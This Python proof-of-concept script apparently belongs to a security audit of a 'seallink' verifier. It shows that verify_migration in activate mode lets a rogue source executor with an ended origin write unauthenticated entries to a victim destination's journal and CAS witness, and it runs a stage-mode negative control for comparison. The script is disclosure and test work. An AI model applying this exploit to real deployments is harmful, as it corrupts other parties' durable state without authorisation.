#!/usr/bin/env python3
"""
PoC for H-S5-04 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
Unauthenticated pre-`dest_accept_stmt` `FencedJournal` & external CAS witness mutation in
`verify_migration(mode="activate")` (`tools/seallink_verifier.py:20487-20496`):
Proof `(a2)` passes live `eff_journal = journal` directly to `self._verify_rebound_pin(s_nrec, src, ...)`
STRICTLY BEFORE verifying `inventory`, `fencing_statement`, `holder_assent`, `holder_manifest`,
or `dest_accept_stmt`! A rogue `source_executor` with an ended origin (`SUBJECT_ENDED`) writes
durable closures to ANY victim `dest_executor`'s `FencedJournal` and advances its CAS witness
with `holder_assent=None, dest_accept_stmt=None, fencing_statement=None`!
"""
from __future__ import annotations

import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s5-04:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc-s5-04:{lbl}".encode("utf-8")).hex()


def main() -> int:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"

    tip_h = 750000
    now = 1770000000
    blks = {_h32(f"blk-{h}"): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("fund")
    fund_txid = _h32("fund-tx")

    # Victim destination executor
    k_dest_own = _kp("dest-own")
    dest_pin = {"name": "id/victim-dest", "owner_policy": k_dest_own["owner_pol"], "registration": {"txid": _h32("dest-reg"), "vout": 0}}

    # Trusted origin certifier (id/reg)
    k_reg_own = _kp("reg-own")
    k_reg_cred = _kp("reg-cred")
    reg_reg = {"txid": _h32("reg-reg"), "vout": 0}
    iss_pin_tr = {"name": "id/reg", "registration": reg_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": k_reg_own["owner_pol"], "registration": reg_reg, "role_policy": {"m": 1, "pks": [k_reg_cred["xonly"]]}}

    ver = Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        trusted_origin_issuer_pins=[iss_pin_tr],
        enabled_modules={"core", "service-migration"},
    )

    # Rogue source executor (id/evil-src) with an ended origin (status_seal spent -> SUBJECT_ENDED)
    k_src_own = _kp("src-own")
    k_src_rcpt = _kp("src-rcpt")
    k_bseal = _kp("bseal")
    k_sseal = _kp("sseal")
    src_reg = {"txid": _h32("src-reg"), "vout": 0}
    src_pin = {"name": "id/evil-src", "owner_policy": k_src_own["owner_pol"], "registration": src_reg}
    holder_pin = {"name": "id/any-holder", "owner_policy": _kp("holder")["owner_pol"], "registration": {"txid": _h32("h-reg"), "vout": 0}}

    bseal_txid = _h32("bseal-tx")
    sseal_txid = _h32("sseal-tx")
    orig_anc_txid = _h32("orig-anc-tx")
    bind_txid = _h32("bind-tx")
    sseal_spend_txid = _h32("sseal-spend")

    orig_p: dict[str, Any] = {
        "binding_seal": {"script_policy": k_bseal["owner_pol"], "txid": bseal_txid, "vout": 0},
        "claims": {"intended_name": "id/evil-src", "intended_owner_policy": k_src_own["owner_pol"]},
        "genesis": GENESIS,
        "issuer": iss_role_pin,
        "name_recovery": {"mode": "none"},
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32("orig-req"),
        "status_seal": {"script_policy": k_sseal["owner_pol"], "txid": sseal_txid, "vout": 0},
        "subject_initial_key": k_src_own["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [k_reg_cred["sk"]])
    oid = sl.object_id(orig_p)
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/evil-src",
        "network": "main",
        "origin_id": oid,
        "owner_policy": k_src_own["owner_pol"],
        "registration": src_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)

    end_env = sl.sign_envelope(
        {
            "basis_sha256": _h32("end-basis"),
            "genesis": GENESIS,
            "issued_at": now - 3600,
            "issuer": iss_role_pin,
            "network": "main",
            "origin_id": oid,
            "reason": "death",
            "status_prev_outpoint": {"txid": sseal_txid, "vout": 0},
            "type": "seallink-end/1",
        },
        [k_reg_cred["sk"]],
    )

    # Manifest for id/evil-src publishing service.receipt_key
    src_man = {
        "network": "main",
        "owner": "id/evil-src",
        "seq": 1,
        "service": {
            "actions": ["mail/read"],
            "endpoint": "https://evil-src.example",
            "receipt_key": k_src_rcpt["xonly"],
            "service_type": "mail",
        },
        "type": "seallink-manifest/1",
    }
    src_man_sha = sl.content_addr(src_man)

    reg_hist = make_name_history(
        "id/reg", reg_reg, k_reg_own["owner_pol"], {"link": {"cred": k_reg_cred["xonly"]}},
        first_height=tip_h - 2200, update_height=tip_h - 2150,
    )
    src_hist = make_name_history(
        "id/evil-src", src_reg, k_src_own["owner_pol"],
        {"link": {"origin": oid}, "m": {"h": src_man_sha, "s": 1}},
        first_height=tip_h - 1900, update_height=tip_h - 1000,
    )
    for hist in (reg_hist, src_hist):
        for u in hist["updates"]:
            u["block_hash"] = _h32(f"blk-{u['confirmed_height']}")
            u["block_time"] = btimes[str(u["confirmed_height"])]

    ch_dict = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _h32(f"blk-{tip_h}"),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")},
            "end": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {"id/reg": reg_hist, "id/evil-src": src_hist},
        "txs": {
            fund_txid: {
                "block_hash": _h32(f"blk-{tip_h - 2500}"),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000000}},
            },
            bseal_txid: {
                "block_hash": _h32(f"blk-{tip_h - 2100}"),
                "block_time": btimes[str(tip_h - 2100)],
                "confirmed_height": tip_h - 2100,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": k_bseal["spk"], "value_sat": 1000, "spent_by_txid": bind_txid}},
            },
            sseal_txid: {
                "block_hash": _h32(f"blk-{tip_h - 2100}"),
                "block_time": btimes[str(tip_h - 2100)],
                "confirmed_height": tip_h - 2100,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": k_sseal["spk"], "value_sat": 1000, "spent_by_txid": sseal_spend_txid}},
            },
            orig_anc_txid: {
                "block_hash": _h32(f"blk-{tip_h - 2050}"),
                "block_time": btimes[str(tip_h - 2050)],
                "confirmed_height": tip_h - 2050,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex(), "value_sat": 0}},
            },
            bind_txid: {
                "block_hash": _h32(f"blk-{tip_h - 1800}"),
                "block_time": btimes[str(tip_h - 1800)],
                "confirmed_height": tip_h - 1800,
                "inputs": [make_segwit_input(bseal_txid, 0, witness_extra=[k_bseal["pk33"]], prevout_script_pubkey_hex=k_bseal["spk"])],
                "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x0C, b1_id, reg_txid_hex=src_reg["txid"], reg_vout=0).hex(), "value_sat": 0}},
            },
            sseal_spend_txid: {
                "block_hash": _h32(f"blk-{tip_h - 50}"),
                "block_time": btimes[str(tip_h - 50)],
                "confirmed_height": tip_h - 50,
                "inputs": [make_segwit_input(sseal_txid, 0, witness_extra=[k_sseal["pk33"]], prevout_script_pubkey_hex=k_sseal["spk"])],
                "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex(), "value_sat": 0}},
            },
        },
    }
    ch = ChainView(ch_dict)
    ob = {"end_record": end_env, "name_binding": b1_obj, "name_binding_txid": bind_txid, "origin": orig_env, "origin_anchor_txid": orig_anc_txid}

    mid = _h32("mig-1")
    inv_obj = {"holder_name": "id/any-holder", "items": [], "label": "primary", "migration_id": mid, "service_type": "mail"}
    inv_sha = sl.sha256(sl.jcs_encode(inv_obj)).hex()
    mig_p = {
        "dest_executor": dest_pin,
        "genesis": GENESIS,
        "holder": holder_pin,
        "inventory_sha256": inv_sha,
        "issued_at": now - 10,
        "journal_commitment": _h32("src-jc"),
        "journal_pos": 1,
        "label": "primary",
        "migration_id": mid,
        "network": "main",
        "outstanding_exposure": [],
        "service_type": "mail",
        "source_executor": src_pin,
        "type": "seallink-migration/1",
    }
    mig_env = sl.sign_envelope(mig_p, [k_src_rcpt["sk"]])
    export_bundle = {
        "inventory": inv_obj,
        "source_journal_commitment": _h32("src-jc"),
        "source_journal_pos": 1,
    }

    # --- POSITIVE EXPLOIT: mode="activate" writes SUBJECT_ENDED to victim journal & advances CAS with ZERO dest_accept_stmt / holder_assent! ---
    cas_v: dict[str, Any] = {}
    j_v = FencedJournal(_h32("j-vic"), external_witness=cas_v, chain_scope=("main", GENESIS))
    r_act = ver.verify_migration(
        mig_env,
        export_bundle,
        j_v,
        ch,
        presented_manifests={"id/evil-src": src_man},
        holder_assent=None,
        dest_accept_stmt=None,
        origin_bundle=ob,
        mode="activate",
        local_executor_pin=dest_pin,
    )
    assert r_act.verdict == "REFUSE" and r_act.refusal_code == "SUBJECT_ENDED", f"unexpected activate result: {r_act}"
    assert j_v.pos == 1 and cas_v["pos"] == 1 and j_v.entries[-1]["body"]["cause"] == "SUBJECT_ENDED", (
        f"Expected unauthenticated activate to write SUBJECT_ENDED to victim journal & CAS, got pos={j_v.pos}"
    )

    # --- NEGATIVE CONTROL: mode="stage" runs with eff_journal=None and writes 0 entries ---
    cas_nc: dict[str, Any] = {}
    j_nc = FencedJournal(_h32("j-nc"), external_witness=cas_nc, chain_scope=("main", GENESIS))
    r_stg = ver.verify_migration(
        mig_env,
        export_bundle,
        j_nc,
        ch,
        presented_manifests={"id/evil-src": src_man},
        origin_bundle=ob,
        mode="stage",
        local_executor_pin=dest_pin,
    )
    assert r_stg.verdict == "REFUSE" and r_stg.refusal_code == "SUBJECT_ENDED"
    assert j_nc.pos == 0 and cas_nc["pos"] == 0, "stage mode must perform 0 journal writes"

    print("PASS H-S5-04 (Class I, HIGH): verify_migration(mode='activate') mutates victim dest_executor FencedJournal & CAS at Proof (a2) L20487 with ZERO holder_assent/fencing_statement/dest_accept_stmt.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
